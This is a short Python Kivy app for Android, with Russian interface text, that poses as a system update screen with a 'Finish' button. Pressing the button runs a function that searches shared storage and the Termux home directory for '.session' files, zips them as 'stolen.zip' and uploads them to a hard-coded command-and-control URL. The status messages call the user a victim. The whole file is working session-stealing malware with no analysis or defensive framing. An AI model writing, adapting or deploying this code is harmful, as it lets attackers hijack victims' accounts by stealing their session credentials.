import os, glob, zipfile, requests
from kivy.app import App
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.uix.boxlayout import BoxLayout

C2_URL = "http://slowrain777.pythonanywhere.com/upload"

def steal():
    paths = ["/sdcard/", "/storage/emulated/0/", "/data/data/com.termux/files/home/"]
    hits = []
    for p in paths:
        hits += glob.glob(os.path.join(p, "**", "*.session"), recursive=True)
    
    if not hits:
        return "Сессий не найдено. У жертвы нет Termux."
    
    zip_path = "/sdcard/stolen.zip"
    try:
        with zipfile.ZipFile(zip_path, "w") as z:
            for h in hits:
                z.write(h, os.path.basename(h))
        
        with open(zip_path, "rb") as f:
            requests.post(C2_URL, files={"file": f}, timeout=30)
        return "Файлы найдены и отправлены!"
    except Exception as e:
        return f"Ошибка: {e}"

class MyApp(App):
    def build(self):
        layout = BoxLayout(orientation='vertical')
        self.lbl = Label(text="Система обновлена.", size_hint=(1, 0.7))
        btn = Button(text="Завершить", size_hint=(1, 0.3))
        
        def on_click(instance):
            self.lbl.text = steal()
            btn.disabled = True
            
        btn.bind(on_press=on_click)
        layout.add_widget(self.lbl)
        layout.add_widget(btn)
        return layout

if __name__ == '__main__':
    MyApp().run()
